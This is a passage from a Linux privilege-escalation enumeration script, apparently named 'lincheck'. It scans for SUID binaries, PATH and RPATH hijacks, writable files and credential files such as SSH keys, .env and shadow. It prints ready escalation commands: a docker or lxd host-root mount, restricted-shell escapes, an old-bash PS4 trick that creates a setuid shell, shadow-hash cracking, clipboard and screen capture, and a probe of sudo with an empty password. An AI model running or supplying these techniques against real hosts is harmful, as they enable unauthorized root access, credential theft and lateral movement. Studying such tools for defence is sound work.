    # not a command: printf formats (%s, %lu) and prose (many words, no shell sign)
    awk -v strong="^($STRONG)\$" -v bare="^($BARE)\$" '
      length($0) > 160 || /^[ \t]*\// || /\t/ { next }
      { w = $1 }
      /%[-0-9.]*l*[sdiuxpc]/ && $0 !~ /[|;&>]|\$\(| -[A-Za-z]/ { next }
      (NF > 5 && $0 !~ /[|;&>$%]| -[A-Za-z]/) { next }
      NF > 1 && ($2 !~ /^[-\/A-Za-z0-9$"%.~]/ || length($0) < 6) { next }
      (w == "sh" || w == "bash") { if ($2 == "-c") print "C\t" $0; next }
      NF == 1 { if (w ~ bare) print "S\t" w; next }
      w ~ strong { print "C\t" $0; next }
      w ~ bare && $0 ~ / -[A-Za-z-]|[\/$%>|;&*]/ { print "C\t" $0 }' "$W/st" | sort -u > "$W/bare"
    if [ "$imp" -gt 0 ]; then
      grep '^C' "$W/bare" | cut -f2- | cap 8 | while read -r l; do hi 'PATH hijack' "$2: $1 runs a command without its path (PATH hijack, it imports system/popen/execvp): $l"; done
      s=$(grep '^S' "$W/bare" | cut -f2 | tr '\n' ' ')
      [ -n "$s" ] && mid "$2: $1 imports system/popen/execvp and holds these command names: $s (ltrace it, or strings, to see what it runs)"
      # a command line built with a format (cp %s %s): an argument with ; or $( ) runs as the owner of the program
      grep -E "^[[:space:]]*(/[A-Za-z0-9_./-]+/)?($BARE)[[:space:]][^%]*%s" "$W/st" | cap 3 | while read -r l; do
        fw=$(printf '%s' "$l" | grep -qE '(^|/)(cp|mv|install|tar|rsync|cat|dd|tee)[[:space:]]' && printf ', and it copies or reads files as root (a path you choose)')
        case $2 in SUID*|sudo*) hi 'Command injection' "$2: $1 builds a command line from its input ($l): an argument with ; or \$(...) runs as the owner$fw";; *) mid "$2: $1 builds a command line from its input: $l";; esac
      done
      # a command with its full path: an old bash as /bin/sh takes an exported function or PS4 from you
      case $2 in SUID*)
        shver
        if [ -n "$SHV" ] && grep -qE '^/[A-Za-z0-9_./-]+/[A-Za-z0-9_.-]+( |$)' "$W/st"; then
          ac=$(grep -E '^/[A-Za-z0-9_./-]+/[A-Za-z0-9_.-]+( |$)' "$W/st" | head -1)
          if vlt "$SHV" 4.2.48; then hi 'Old bash function or PS4' "$2: $1 runs $ac through /bin/sh, which is bash $SHV: function ${ac%% *}() { /bin/sh -p; }; export -f ${ac%% *}; then run $1"
          elif vlt "$SHV" 4.4; then hi 'Old bash function or PS4' "$2: $1 runs $ac through /bin/sh, which is bash $SHV: env -i SHELLOPTS=xtrace PS4='\$(cp /bin/sh /tmp/r; chmod 4755 /tmp/r)' $1"; fi
        fi;;
      esac
    elif have ldd && ldd "$1" 2>&1 | grep -q 'not a dynamic'; then
      # a static binary has no import table to read: a command line that starts with a common program counts
      grep '^C' "$W/bare" | cut -f2- | cap 8 | while read -r l; do
        case ${l%% *} in *[!a-z0-9_-]*) mid "$2: $1 holds a command line without a path: $l";; *)
          if printf '%s\n' "${l%% *}" | grep -qE "^($STRONG)\$"; then hi 'PATH hijack' "$2: static $1 holds a command line without a path (PATH hijack): $l"; else mid "$2: $1 holds a command line without a path: $l"; fi;; esac
      done
    else
      grep '^C' "$W/bare" | cut -f2- | cap 5 | while read -r l; do mid "$2: $1 holds a command line without a path: $l"; done
    fi
    refs "$1" "$2" "$W/st"; RL=
    have ldd && ldd "$1" 2>/dev/null | grep 'not found' | while read -r l; do mid "$2: $1 needs a missing library: $l"; done
    rp=
    if have readelf; then rp=$(readelf -d "$1" 2>/dev/null | grep -E 'RPATH|RUNPATH' | sed 's/.*\[\(.*\)\].*/\1/')
    elif have objdump; then rp=$(objdump -p "$1" 2>/dev/null | awk '$1 == "RPATH" || $1 == "RUNPATH" {print $2}'); fi
    [ -n "$rp" ] && printf '%s
' "$rp" | tr ':' '
' | while read -r d; do
      case $d in '$ORIGIN'*) d=${1%/*}${d#\$ORIGIN};; '${ORIGIN}'*) d=${1%/*}${d#\$\{ORIGIN\}};; esac
      case $d in
        ''|.|./*|[!/]*) mid "$2: $1 has a relative library path '$d': the folder it is started from is searched (a setuid program may ignore it)";;
        *) if [ -d "$d" ]; then [ -w "$d" ] && hi 'RPATH or RUNPATH hijack' "$2: $1 loads libraries from $d, which you can write: plant a library it needs (ldd $1) with a constructor"
           else e=$d; while [ -n "$e" ] && [ ! -d "$e" ]; do e=${e%/*}; done; [ -n "$e" ] && [ -w "$e" ] && [ ! -k "$e" ] && hi 'RPATH or RUNPATH hijack' "$2: $1 loads libraries from $d, which does not exist, and you can write $e: create it"; fi;;
      esac
    done
    return
  fi
  istext "$1" || return
  # each line with a wildcard command, after the last cd before it: the folder it runs in
  awk '/(^|[;&|[:space:]])cd[[:space:]]/ { s = $0; sub(/.*cd[[:space:]]+/, "", s); sub(/[[:space:];&|)].*/, "", s); wd = s } { print wd "\t" NR ": " $0 }' "$1" 2>/dev/null |
    grep -E "[[:space:];&|(/\`]($WCMD)[[:space:]][^|;&#]*([*]|[\$]@|[\$][*])" | cap 5 | while IFS="$TAB" read -r wd l; do
    wcl "$l" "$2: $1" "$wd" </dev/null
  done
  shflaw "$1" "$2"
  case "$1:$(head -c 120 "$1" 2>/dev/null | head -1)" in *.py:*|*:'#!'*python*) pyimp "$1" "$2";; esac
  case $1 in *.js) [ -d "${1%/*}/node_modules" ] && [ -w "${1%/*}/node_modules" ] && [ "$myuid" != 0 ] && hi 'Writable node_modules' "$2: $1 loads modules from ${1%/*}/node_modules, which you can write";; esac
  refs "$1" "$2" "$1"
  n=$(grep -cE "$RISKY" "$1" 2>/dev/null)
  [ "${n:-0}" -gt 0 ] && { inf "$1: $n lines to read (eval, includes, command building, PATH):"; grep -nE "$RISKY" "$1" 2>/dev/null | cut -c1-160 | cap 6 | ind; }
}
chk() {   # chk PATH CONTEXT
  [ "$myuid" = 0 ] && return
  case $1 in /dev/*|/proc/*|/sys/*|/tmp|/var/tmp|/dev/shm|/|'') return;; /*) ;; *) return;; esac
  grep -qxF "$1" "$W/seen" && return; printf '%s\n' "$1" >> "$W/seen"
  if [ ! -e "$1" ]; then
    d=${1%/*}; while [ -n "$d" ] && [ ! -d "$d" ]; do d=${d%/*}; done; [ -z "$d" ] && d=/
    if [ -w "$d" ]; then hi 'Missing file run by root' "$2: $1 does not exist and you can write $d: create it"; else det "$2: $1 does not exist"; fi
    return
  fi
  [ -w "$1" ] && hi "$(kc "$2")" "$2: you can write $1"
  d=${1%/*}
  while [ -n "$d" ]; do
    if [ -w "$d" ]; then
      if [ -k "$d" ]; then mid "$2: $1 sits in the sticky world-writable folder $d (fs.protected_symlinks=${PSYM:-?}: 0 means a link you plant there is followed)"; else hi 'Writable parent folder' "$2: you can write the folder $d above $1: replace the file"; fi
      break
    fi
    d=${d%/*}
  done
  scan "$1" "$2"
}

# ---- one walk of the filesystem: SUID, SGID, writable, and file names worth reading ----
NAMES='id_rsa id_dsa id_ecdsa id_ed25519 *.pem *.ppk *.key *.kdbx *.kdb *.keytab krb5cc_* *.ovpn *.pfx *.p12 *.jks *.keystore .htpasswd htpasswd .git-credentials .netrc .pgpass .my.cnf .env .env.* wp-config.php configuration.php settings.php config.inc.php LocalSettings.php database.yml config.php db.php web.config appsettings*.json application.properties application.yml tomcat-users.xml context.xml credentials.xml master.key hudson.util.Secret *.tfstate *.tfvars .vault-token .google_authenticator pgadmin4.db *.sqlite *.sqlite3 *.db *.mdb *.sql *.sql.gz *.bak *.backup *.old *.orig *.save *.swp *.zip *.7z *.rar *.tar *.tar.gz *.tgz *.tar.bz2 shadow* passwd.* gshadow* *.pcap *.pcapng *.cap *.dit authorized_keys .rhosts hosts.equiv .Xauthority sitemanager.xml recentservers.xml *.rdp *.remmina rclone.conf .s3cfg credentials .boto preseed.cfg *.preseed anaconda-ks.cfg ks.cfg user-data.txt *.gpg *.pgp *.asc logins.json key4.db key3.db *_history .viminfo .lesshst *.doc *.docx *.xls *.xlsx *.ppt *.pptx *.odt *.ods *.pdf *.csv docker-compose.yml docker-compose.yaml .dockercfg kubeconfig *.vmdk *.vhd *.vhdx local.txt proof.txt user.txt root.txt'
# names that only hint at a secret: kept unless the file is code, a picture or a word that merely holds "pass"
SOFT='*pass* *Pass* *PASS* *cred* *Cred* *CRED* *secret* *Secret* *SECRET*'
NOISE='^/(usr/(share|lib|lib32|lib64|libexec|include|src|bin|sbin|games|[^/]*-w64-mingw32)|lib|lib32|lib64|bin|sbin|boot|etc/(ssl/certs|ca-certificates|alternatives|fonts|X11|xml|apparmor[.]d|pam[.]d|pki/ca-trust|pki/tls/certs|security|apt/trusted[.]gpg[.]d|passwd-?$|shadow-?$|gshadow-?$)|var/lib/(dpkg|apt|ucf|mlocate|plocate|systemd|command-not-found|PackageKit|app-info|swcatalog|texmf|gems|dkms|initramfs-tools|aspell|dictionaries-common|doc-base|pam|sgml-base|smartmontools|colord)|var/cache|var/log/[^/]*[.]old$)|/(node_modules|site-packages|dist-packages|vendor/bundle|venvs|__pycache__|[.]cache|[.]cargo|[.]rustup|[.]npm|gems)/|/(LOG|known_hosts|[.]xsession-errors)[.]old$'
# tops: from ls -ld lines, the entries whose folder the same owner does not own (the top of each tree), as OWNER <tab> PATH
tops() {
  awk '{ u = $3; p = $0; for (i = 1; i <= 8; i++) sub(/^ *[^ ]+ +/, "", p); sub(/ -> .*/, "", p) }
    NR == FNR { if (substr($1, 1, 1) == "d") D[u SUBSEP p] = 1; next }
    { d = p; sub(/\/[^\/]*$/, "", d); if (!((u SUBSEP d) in D)) print u "\t" p }' "$1" "$1"
}
walk() {
  PR='-path /proc -o -path /sys -o -path /dev -o -path /run -o -path /snap -o -path /var/lib/docker -o -path /var/lib/containerd -o -path /var/lib/lxcfs -o -path /var/lib/snapd'
  NETFS=$(awk '$3 ~ /^(nfs|nfs4|cifs|smbfs|smb3|9p|ceph|glusterfs|fuse[.]sshfs|afs|ncpfs)$/ && $2 !~ /[\\ ]/ {print $2}' /proc/mounts 2>/dev/null)
  for m in $NETFS; do PR="$PR -o -path $m"; done
  GX=; for g in $mygids; do GX="$GX -o ( -group $g -perm -0020 )"; done
  # groups that say something: a group of people (gid 1000 and up) gets every file it owns,
  # a system group gets the files that it can read and others cannot
  GR=; GRX=; pg=$(id -g)
  for g in $mygids; do
    [ "$g" = "$pg" ] && continue
    gn=$(awk -F: -v g="$g" '$3 == g {print $1}' /etc/group 2>/dev/null)
    inlist "$gn" "cdrom floppy audio dip plugdev users netdev bluetooth scanner dialout games tty lp voice fax tape sambashare kaboxer render sgx" && continue
    GR="$GR $g"
    if [ "$g" -ge 1000 ] 2>/dev/null; then GRX="$GRX -o -group $g"; else GRX="$GRX -o ( -group $g -perm -0040 ! -perm -0004 )"; fi
  done
  set -f
  NX=; RX=
  for n in $NAMES; do NX="$NX -o -name $n"; RX="$RX|$(printf '%s' "$n" | sed 's/[.]/[.]/g; s/+/[+]/g; s/\*/.*/g')"; done
  for n in $SOFT; do NX="$NX -o -name $n"; done
  T 600 find / \( $PR \) -prune -o \( -type f \( -perm -4000 -o -perm -2000 -o -perm -0002 -o \( -user "$myuid" -perm -0200 \) $GX $NX $GRX \) -o -type d \( -perm -0002 -o \( -user "$myuid" -perm -0200 \) $GX -o -name .git $GRX \) \) -exec ls -ldn {} + 2>/dev/null > "$W/walk"
  set +f
  awk -v uid="$myuid" -v gids="$mygids" -v grs="$GR" -v home="$HOME" -v rx="^(${RX#|})\$" -v noise="$NOISE" -v d="$W" '
    BEGIN { n = split(gids, a, " "); for (i = 1; i <= n; i++) G[a[i]] = 1; n = split(grs, a, " "); for (i = 1; i <= n; i++) GR[a[i]] = 1 }
    { perms = $1; u = $3; g = $4; p = $0; for (i = 1; i <= 8; i++) sub(/^ *[^ ]+ +/, "", p)
      t = substr(perms, 1, 1); k = (u == uid) ? 2 : (g in G) ? 5 : 8
      r = substr(perms, k, 1) == "r"; w = substr(perms, k + 1, 1) == "w"
      if (t == "-" && substr(perms, 4, 1) ~ /[sS]/) { print p > (d "/suid"); if ($2 > 1) print $2 " names: " p > (d "/suidln") }
      if (uid != 0 && (g in GR) && u != uid && substr(perms, 5, 1) == "r" && (g >= 1000 || substr(perms, 8, 1) != "r") && p !~ /^\/(tmp|var\/tmp|dev\/shm)\//) print g "\t" perms " " u ":" g " " p > (d "/grp")
      if (t == "-" && substr(perms, 7, 1) ~ /[sS]/) print p > (d "/sgid")
      tmp = (p ~ /^\/(tmp|var\/tmp|dev\/shm|var\/lock|var\/crash|var\/lib\/php\/sessions|var\/spool\/samba|var\/metrics|usr\/share\/ppd\/custom)(\/|$)/)
      inhome = (home != "" && home != "/" && index(p, home "/") == 1) || p == home
      if (uid != 0 && w && u != uid && !tmp) print perms "\t" p > (d "/wother")
      if (uid != 0 && w && u == uid && !tmp && !inhome) print perms "\t" p > (d "/wown")
      b = p; sub(/.*\//, "", b)
      if (t == "d" && b == ".git") print p > (d "/git")
      if (t == "-" && p !~ noise) { lb = tolower(b)
        soft = (lb ~ /pass|cred|secret/ && lb !~ /[.](pyc?|pl|pm|rb|js|ts|go|c|h|cpp|java|class|a|so|o|load|desktop|png|svg|jpg|gif|ico|css|html?|mo|po|[0-9]|ps1|exe|dll|rs|md|rst|service|cs|sln|csproj|vb|kt|swift|lua|el|tcl|pas)$/ && lb !~ /bypass|passive|compass|passthr|passport|passes|passlib|passag|passenger|credit|incred|sacred|secretar/)
        if (b ~ rx || soft) print (r ? "r" : "-") "\t" p > (d "/names") }
    }' "$W/walk"
  for f in suid sgid suidln grp wother wown git names; do [ -f "$W/$f" ] || : > "$W/$f"; done
}

main() {
printf '%slincheck%s  %s  user %s  host %s\n' "$cB" "$c0" "$(date '+%Y-%m-%d %H:%M' 2>/dev/null)" "$me" "$(hostname 2>/dev/null)"
[ "$myuid" = 0 ] && inf "You are root already: the writable checks are skipped, the loot lists still run."

sec "0. Host"
KR=$(uname -r 2>/dev/null); KV=${KR%%-*}
OSN=$( (. /etc/os-release 2>/dev/null; printf '%s' "$PRETTY_NAME") ); [ -n "$OSN" ] || OSN=$(head -1 /etc/issue 2>/dev/null)
OSID=$( (. /etc/os-release 2>/dev/null; printf '%s %s' "$ID" "$VERSION_ID") )
inf "$(id 2>/dev/null)"
inf "$OSN, kernel $KR, $(uname -m 2>/dev/null)"
det "shell $0 / ${SHELL:-?}, PATH $PATH"
# P1: a restricted shell (rbash and friends, a read-only PATH, or set -r): name the escape with a program the PATH holds
LSHELL=$(awk -F: -v u="$me" '$1 == u {print $7}' /etc/passwd 2>/dev/null)
RSH=0; case $LSHELL in *rbash*|*lshell*|*rksh*|*rzsh*|*rssh*|*git-shell*) RSH=1;; esac
case $- in *r*) RSH=1;; esac
if [ "$RSH" = 1 ]; then
  esc=; for b in vi vim ed ssh awk gawk man less more find python python3 perl lua tar git env nmap ftp scp; do have "$b" && esc="$esc $b"; done
  mid "restricted shell ($LSHELL): escape it. PATH holds:$esc  -> ssh host -t 'bash --noprofile', vi :set shell=/bin/sh then :shell, awk 'BEGIN{system(\"/bin/sh\")}', find . -exec /bin/sh \\;, python3 -c 'import os;os.system(\"/bin/sh\")', env /bin/sh, BASH_CMDS[a]=/bin/sh;a. Run this script again with: sh lincheck.sh"
fi
tl=; for t in gcc cc make python3 python python2 perl ruby php node go curl wget nc ncat socat gdb strace ltrace strings readelf base64 xxd docker lxc kubectl git ssh; do have "$t" && tl="$tl $t"; done
det "tools:$tl"
det "ASLR $(cat /proc/sys/kernel/randomize_va_space 2>/dev/null), ptrace_scope $(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null), unprivileged userns $(cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null || echo '?'), SELinux $( (getenforce 2>/dev/null) || echo no), AppArmor $( [ -d /sys/kernel/security/apparmor ] && echo yes || echo no), TIOCSTI $(cat /proc/sys/dev/tty/legacy_tiocsti 2>/dev/null || echo '?'), modules_disabled $(cat /proc/sys/kernel/modules_disabled 2>/dev/null || echo '?')"
for m in /tmp /dev/shm /var/tmp; do o=$(awk -v m="$m" '$2 == m {print $4}' /proc/mounts 2>/dev/null | tail -1); case $o in *noexec*) mid "$m is mounted noexec: run tools from another folder";; esac; done
det "umask $(umask 2>/dev/null)"
# the network of this host: a second network, a route, a neighbour or a name server is the next target. With no ip tool the kernel
# tables give the same facts (/proc/net/fib_trie holds the local addresses, /proc/net/arp the neighbours)
CNIF='^(lo|docker|br-|veth|lxc|lxd|virbr|cni|flannel|cali)'
if have ip; then
  ip -o -4 addr 2>/dev/null | awk -v c="$CNIF" '$2 !~ c {print $2, $4}' > "$W/addr"
  nb=$(ip neigh 2>/dev/null | awk '$NF != "FAILED" && $NF != "INCOMPLETE" && $1 !~ /^fe80/ {print $1}' | sort -u | tr '\n' ' ')
  ip route 2>/dev/null | cap 12 | while read -r l; do det "route: $l"; done
  ip route 2>/dev/null | awk -v c="$CNIF" '$1 != "default" && $2 == "via" && $0 !~ c {print $1 " via " $3}' | sort -u | cap 6 | while read -r l; do mid "route to another network through a gateway: $l"; done
else
  awk '/32 host/ {print "- " f} {f = $2}' /proc/net/fib_trie 2>/dev/null | sort -u | grep -v ' 127[.]' > "$W/addr"
  nb=$(awk 'NR > 1 && $3 != "0x0" {print $1}' /proc/net/arp 2>/dev/null | sort -u | tr '\n' ' ')
  [ -s "$W/addr" ] || { have ifconfig && ifconfig 2>/dev/null | awk '/inet / && $2 !~ /^127[.]/ {print "-", $2}' | sed 's/addr://' > "$W/addr"; }
fi
[ -s "$W/addr" ] && inf "addresses: $(awk '{ o = o (NR > 1 ? ", " : "") ($1 == "-" ? "" : $1 " ") $2 } END { print o }' "$W/addr")"
nn=$(awk '{ split($2, a, "."); print a[1] "." a[2] "." a[3] }' "$W/addr" 2>/dev/null | sort -u | wc -l)
[ "$nn" -gt 1 ] && mid "this host sits in $(( nn + 0 )) networks: a pivot to the others (forward through this host: ssh -D, chisel)"
[ -n "$nb" ] && inf "neighbours, hosts this one talked to: $nb"
ns=$(awk '$1 == "nameserver" {print $2}' /etc/resolv.conf 2>/dev/null | tr '\n' ' '); sd=$(awk '$1 == "search" || $1 == "domain" { $1 = ""; print }' /etc/resolv.conf 2>/dev/null | tr '\n' ' ')
ns=${ns% }; sd=${sd% }; [ -n "$ns$sd" ] && inf "DNS: nameserver ${ns:-none}${sd:+, search domain$sd}"
hf=$(grep -vE '^[[:space:]]*(#|$)' /etc/hosts 2>/dev/null | grep -vE '^(127[.]0[.][01][.]1|::1|f[ef]0[0-2]::[0-9a-f]*)[[:space:]]' | awk '{ $1 = $1; print }' | cap 8 | awk '{ o = o (NR > 1 ? "; " : "") $0 } END { print o }')
[ -n "$hf" ] && mid "/etc/hosts names other hosts: $hf"

det "walking the filesystem once (SUID, writable, file names) ..."
walk
det "walk done: $(wc -l < "$W/walk") entries, $(wc -l < "$W/suid") SUID, $(wc -l < "$W/wother") writable that are not yours"
pkgdb
if [ "$PKG" = 1 ]; then det "package database read: $(wc -l < "$PL.s") files that a package owns (their content is trusted, write access is still checked)"
else det "no dpkg, rpm, apk or pacman database: default files are told apart by name only"; fi

sec "1. Identity, users and groups"
for g in $mygroups; do
  case $g in
    docker) hi 'Group docker' "group docker: docker run -v /:/mnt --rm -it <image> chroot /mnt sh  (docker images lists what is local)";;
    incus) mid "group incus: the incus-user project only (privileged containers and host disks are refused there); incus-admin is the root route";;
    lxd|lxc|incus-admin) hi 'Group lxd' "group $g: privileged container with the host / mounted (lxc init <image> x -c security.privileged=true; lxc config device add x d disk source=/ path=/mnt/root recursive=true)";;
    disk) hi 'Group disk' "group disk: read any file from the raw device (debugfs /dev/sdXN, then cat /etc/shadow or /root/.ssh/id_rsa)";;
    shadow) hi 'Group shadow' "group shadow: cat /etc/shadow, then crack the hashes";;
    sudo|wheel|admin) mid "group $g: sudo works with the password of $me. Once you have it: sudo -l, then sudo su -";;
    root) mid "group root (gid 0): look at what gid 0 can write, section 9";;
    adm) mid "group adm: read /var/log for passwords and typed commands (grep -ri pass /var/log; aureport --tty)";;
    systemd-journal) mid "group systemd-journal: journalctl shows every unit's log, grep it for passwords";;
    video) mid "group video: read the console framebuffer (cat /dev/fb0 > /tmp/s.raw; size in /sys/class/graphics/fb0/virtual_size)";;
    staff) mid "group staff: /usr/local/bin and /usr/local/sbin are yours to write: PATH hijack of a root job";;
    kmem) mid "group kmem: read /dev/mem and /dev/kmem";;
    input) mid "group input: read keystrokes from /dev/input/event*";;
    libvirt|kvm|libvirt-qemu) mid "group $g: define a VM that mounts the host disk (virsh)";;
    wireshark|pcap|tcpdump) mid "group $g: capture traffic (dumpcap -i any -w /tmp/c.pcap), look for cleartext logins";;
    lpadmin) mid "group lpadmin: CUPS admin (cupsctl, ErrorLog file read)";;
    backup|operator|bacula) mid "group $g: read backup files and devices";;
  esac
done
# what each group gives: every file of a group of people, and for a system group the files that others cannot read
for g in $GR; do
  n=$(awk -F '\t' -v g="$g" '$1 == g' "$W/grp" | wc -l); [ "$n" -gt 0 ] || continue
  gn=$(awk -F: -v g="$g" '$3 == g {print $1}' /etc/group 2>/dev/null)
  if [ "$g" -ge 1000 ] 2>/dev/null; then mid "group $gn ($g) owns $n files or folders that are not yours:"; else mid "group $gn ($g) reads $n files or folders that others cannot:"; fi
  awk -F '\t' -v g="$g" '$1 == g {print $2}' "$W/grp" | rows 5
done
awk -F: '$3 == 0 && $1 != "root" {print $1}' /etc/passwd 2>/dev/null | while read -r u; do hi '/etc/passwd weakness' "second uid 0 account in /etc/passwd: $u"; done
awk -F: 'length($2) > 2 {print $1 ":" $2}' /etc/passwd 2>/dev/null | while read -r l; do hi '/etc/passwd weakness' "password hash inside /etc/passwd: $l"; done
awk -F: 'NF > 2 && $2 == "" {print $1}' /etc/passwd 2>/dev/null | while read -r u; do hi '/etc/passwd weakness' "account $u has an empty password field in /etc/passwd: su $u (no password)"; done
awk -F: 'NF > 2 && $2 != "" && $2 != "x" && $2 != "!" && $2 != "*" {print $1 ":" $2}' /etc/group 2>/dev/null | while read -r l; do mid "group password in /etc/group: $l (newgrp, crack it)"; done
# a strong group without a password in /etc/gshadow (a file only root reads) takes any account as a member: sg runs one command in the
# group. The probe LinEnum-ng runs: sg <group> -c id, with no terminal, so a group that has a password answers no at once. The result is
# read, nothing else runs in the group
if have sg && [ "$myuid" != 0 ] && [ "$NOTTY" = 1 ]; then
  tm=; have timeout && tm='timeout 4'
  for g in sudo wheel admin root docker lxd incus-admin disk shadow adm staff; do
    inlist "$g" "$mygroups" && continue
    grep -q "^$g:" /etc/group 2>/dev/null || continue
    sgo=$(NT $tm sg "$g" -c 'id -Gn' 2>/dev/null </dev/null | head -1)
    inlist "$g" "$sgo" && hi 'Group without a password' "group $g has no password and takes you as a member: sg $g -c '<command>', or newgrp $g for a shell in it (then use the group: see what group $g gives in the lines of this section)"
  done
fi
SHUSERS=$(awk -F: '$7 !~ /(nologin|false|sync|halt|shutdown)$/ {print $1}' /etc/passwd 2>/dev/null | tr '\n' ' ')
inf "accounts with a shell: $SHUSERS"
# pam_faillock or pam_tally2 with a deny count: a wrong try counts against the account (sections 2 and 17 use this)
FL=$(grep -lsE 'pam_(faillock|tally2)[.]so.*deny=[1-9]' /etc/pam.d/* 2>/dev/null | head -1)
[ "$myuid" != 0 ] && [ -r /etc/security/faillock.conf ] && grep -qE '^[[:space:]]*deny[[:space:]]*=[[:space:]]*[1-9]' /etc/security/faillock.conf && FL=${FL:-/etc/security/faillock.conf}
for f in /etc/shadow /etc/shadow- /etc/gshadow /etc/security/opasswd /etc/master.passwd; do
  [ -r "$f" ] && [ "$myuid" != 0 ] && { hi 'Readable /etc/shadow' "you can read $f: crack the hashes"; grep -v ':[!*]*:' "$f" 2>/dev/null | cut -c1-120 | ind; }
done
[ "$myuid" -gt 2147483647 ] 2>/dev/null && hi 'polkit CVE-2018-19788' "uid above INT_MAX: polkit CVE-2018-19788, systemctl and pkexec run without authentication"
who 2>/dev/null | grep -v "^$me " | cap 10 | while read -r l; do inf "logged in: $l"; done
# who logs in here and from where: an account that logs in is a person (its files, its habits), a source address is another host
ll=$(T 5 lastlog 2>/dev/null | awk 'NR > 1 && $0 !~ /Never logged in|[*][*]/ {print $1}' | cap 20 | tr '\n' ' ')
[ -n "$ll" ] && inf "accounts that have logged in (lastlog): $ll"
T 5 last -n 60 2>/dev/null | awk '$1 != "reboot" && $1 != "wtmp" && $3 ~ /^[0-9A-Za-z:.-]+$/ && $3 ~ /[.:]/ && $3 !~ /^:[0-9]/ {print $1 " from " $3}' | sort | uniq -c | sort -rn | cap 6 | while read -r c l; do inf "login seen in wtmp: $l ($c times)"; done
ld=$(awk '$1 ~ /^(PASS_MAX_DAYS|PASS_MIN_DAYS|PASS_MIN_LEN|ENCRYPT_METHOD|UMASK)$/ {printf "%s%s %s", s, $1, $2; s = ", "}' /etc/login.defs 2>/dev/null)
[ -n "$ld" ] && det "login.defs: $ld"
case $ld in *'ENCRYPT_METHOD MD5'*|*'ENCRYPT_METHOD DES'*) mid "login.defs sets a weak hash method for new passwords (${ld##*ENCRYPT_METHOD }): a shadow hash from this host cracks fast";; esac
# trust files of the r-commands and of SSH host-based logins, and .plan / .project notes a person left
for f in /etc/hosts.equiv /etc/shosts.equiv /root/.rhosts /root/.shosts /home/*/.rhosts /home/*/.shosts; do
  [ -s "$f" ] && [ -r "$f" ] && mid "trust file $f: a host (and account) named there logs in without a password (rlogin, rsh, ssh host-based): $(grep -vE '^[[:space:]]*(#|$)' "$f" 2>/dev/null | cap 4 | tr '\n' ';')"
done
for f in /home/*/.plan /home/*/.project /root/.plan; do
  [ -s "$f" ] && [ -r "$f" ] && [ ! -O "$f" ] && { mid "note of an account: $f"; cut -c1-160 "$f" 2>/dev/null | rows 4; }
done
# N1: other accounts that sit in a group worth having (take one of them, then use its group)
for g in sudo wheel admin docker lxd incus disk shadow adm root; do
  mem=$(awk -F: -v g="$g" '$1 == g {print $4}' /etc/group 2>/dev/null | tr ',' ' ')
  for u in $mem; do [ "$u" = "$me" ] && continue; printf '%s ' "$mem" | grep -qw "$u" && mid "account $u is in group $g: taking it gives $g (lateral target)"; done 2>/dev/null
done | awk '!s[$0]++'
# N3: a clipboard or an X display you can reach (another user's typed passwords, a screenshot)
if [ -n "$DISPLAY" ] || [ -n "$WAYLAND_DISPLAY" ]; then
  for c in xclip xsel wl-paste; do have "$c" && { cb=$(T 3 $c -o 2>/dev/null || T 3 $c 2>/dev/null); [ -n "$cb" ] && { mid "the clipboard holds text (a password may be in it): $c -o"; printf '%s\n' "$cb" | cut -c1-80 | cap 2 | ind; cand "the clipboard" "$cb"; break; }; }; done
  have xdotool && mid "DISPLAY $DISPLAY is set: xdotool can type keys into the session, xwd takes a screenshot"
fi
for xa in /home/*/.Xauthority /root/.Xauthority; do [ -r "$xa" ] && [ ! -O "$xa" ] && [ "$myuid" != 0 ] && mid "you can read $xa: XAUTHORITY=$xa DISPLAY=:0 xwd -root takes that user's screen"; done
have gpg && T 3 gpg -K 2>/dev/null | grep -q '^sec' && mid "gpg -K shows secret keys for this user (decrypt files, sign)"

sec "2. sudo and doas"
# the kind of program a rule runs: the variable that steers it differs per language
stype() {   # stype PATH: python, bash, sh, perl, ruby, node, php, elf, or nothing
  if [ -f "$1" ] && [ -r "$1" ]; then
    if iself "$1"; then case $(gname "$1") in python|perl|ruby|node|php) gname "$1";; *) echo elf;; esac; return; fi
    case $(head -c 120 "$1" 2>/dev/null | head -1) in
      '#!'*python*) echo python;; '#!'*bash*) echo bash;; '#!'*perl*) echo perl;; '#!'*ruby*) echo ruby;; '#!'*node*) echo node;; '#!'*php*) echo php;; '#!'*/sh*|'#!'*dash*) echo sh;;
    esac
  else case $(gname "$1") in python|perl|ruby|node|php|bash) gname "$1";; esac; fi
}
pyimports() { grep -hoE '^[[:space:]]*(import|from)[[:space:]]+[A-Za-z0-9_.]+' "$1" 2>/dev/null | awk '{print $2}' | sort -u | tr '\n' ' '; }
: > "$W/sbins"
if have sudo; then
  SV=$(sudo -V 2>/dev/null | sed -n '1s/.*version //p'); inf "sudo $SV"
  [ -n "$SV" ] && vlt "$SV" 1.8.28 && ker "old sudo $SV: several published local bugs below 1.8.28 (searchsploit sudo)"
  SL=$(T 8 sudo -n -l 2>&1 </dev/null); SNL=0
  SEMP=
  case $SL in *"may run the following"*) SNL=1;; *)
    # one try with the empty password, the step LinEnum-ng runs (echo '' | sudo -S -l -k): an account without a password lists its rules
    # this way. -k: the time stamp is not written. Not done where a wrong try counts against the account (pam_faillock, pam_tally2)
    SE=; if [ -z "$FL" ] && [ "$myuid" != 0 ] && printf '%s' "$SL" | grep -q 'password is required'; then SE=$(printf '\n' | T 8 sudo -S -p '' -l -k 2>&1); fi
    case $SE in
      *"may run the following"*) SL=$SE; SNL=1; SEMP=1; hi 'Empty password' "sudo takes the empty password of $me: at the password prompt of sudo press Enter (sudo -l, then the rules below)";;
      *) inf "sudo -l needs the password of $me ($(printf '%s' "$SL" | tail -1)). Once you have it, type: sudo -l";;
    esac;;
  esac
  PTS=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null)
  # the listing came without a password although no rule says NOPASSWD: the time stamp is live. Read from the listing: no command runs through sudo
  if [ "$SNL" = 1 ] && [ -z "$SEMP" ] && [ "$myuid" != 0 ] && ! printf '%s\n' "$SL" | grep -q 'NOPASSWD'; then
    mid "sudo -l answered without a password and no rule says NOPASSWD: the sudo time stamp looks live, the rules below run without a password until it ends (test: sudo -n true)"
  elif [ "$PTS" = 0 ] && [ "$myuid" != 0 ] && ! printf '%s\n' "$SL" | grep -qE 'NOPASSWD: *ALL'; then
    # another shell of this account that used sudo in the last 15 minutes holds a time stamp that gdb can take over
    os=$(ps -o sid= -p $$ 2>/dev/null | tr -d ' ')
